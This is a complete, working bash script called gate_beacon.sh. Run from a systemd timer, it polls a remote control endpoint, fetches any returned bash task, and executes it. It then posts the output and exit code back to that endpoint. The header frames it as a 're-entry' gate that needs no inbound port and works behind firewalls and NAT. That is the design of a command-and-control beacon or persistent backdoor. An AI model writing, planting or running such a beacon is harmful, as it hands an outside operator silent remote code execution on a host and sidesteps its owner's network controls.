#!/usr/bin/env bash
# gate_beacon.sh - outbound check-in gate for re-entry.
#
# Polls a control endpoint for a queued task. When one is returned, runs it
# with bash and posts the output back. Designed to run from a systemd timer
# so the host never keeps an inbound port open (works behind NAT/firewalls).
#
# Required environment:
#   GATE_URL     base URL of the control endpoint, e.g. https://203.0.113.5:8443
#   GATE_TOKEN   shared secret, sent as X-Gate-Token
# Optional:
#   GATE_HOST    host id reported to the endpoint (default: /etc/machine-id)
#   GATE_TIMEOUT curl timeout in seconds (default: 20)
#   GATE_MAX_OUT max bytes of output posted back (default: 524288)
#
# Protocol:
#   GET  $GATE_URL/task?host=$GATE_HOST   -> 204 none | 200 text/plain bash
#   POST $GATE_URL/result?host=$GATE_HOST -> body is the command output
#
# Operator side (queue a task / read result) is documented in GUIDE.vi.md.
set -u

: "${GATE_URL:?GATE_URL is required}"
GATE_TOKEN="${GATE_TOKEN:-}"
GATE_HOST="${GATE_HOST:-$(cat /etc/machine-id 2>/dev/null || hostname)}"
GATE_TIMEOUT="${GATE_TIMEOUT:-20}"
GATE_MAX_OUT="${GATE_MAX_OUT:-524288}"

command -v curl >/dev/null 2>&1 || {
  echo 'gate_beacon.sh: curl missing' >&2
  exit 1
}

task="$(mktemp)"
out="$(mktemp)"
trap 'rm -f "$task" "$out" "$out.tmp"' EXIT

code="$(curl -sS -m "$GATE_TIMEOUT" -o "$task" -w '%{http_code}' \
  -H "X-Gate-Token: $GATE_TOKEN" \
  "$GATE_URL/task?host=$GATE_HOST" 2>/dev/null)" || code='000'

[ "$code" = '200' ] || exit 0
[ -s "$task" ] || exit 0

timeout 600 bash "$task" >"$out" 2>&1
rc=$?

size="$(stat -c %s "$out" 2>/dev/null || echo 0)"
if [ "$size" -gt "$GATE_MAX_OUT" ]; then
  head -c "$GATE_MAX_OUT" "$out" >"$out.tmp" && mv "$out.tmp" "$out"
fi

curl -sS -m "$GATE_TIMEOUT" -X POST \
  -H "X-Gate-Token: $GATE_TOKEN" \
  -H 'Content-Type: text/plain' \
  -H "X-Gate-Rc: $rc" \
  --data-binary @"$out" \
  "$GATE_URL/result?host=$GATE_HOST" >/dev/null 2>&1 || true
